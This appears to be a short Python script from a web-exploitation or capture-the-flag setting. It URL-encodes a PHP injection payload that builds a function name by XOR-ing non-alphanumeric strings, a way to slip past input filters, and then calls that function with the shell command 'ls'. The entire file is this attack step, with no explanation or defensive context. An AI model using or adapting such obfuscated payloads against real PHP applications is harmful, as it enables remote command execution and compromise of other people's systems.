import urllib.parse

s = '$__="!+/(("^"~{`{|";$__("ls");'

print(urllib.parse.quote(s))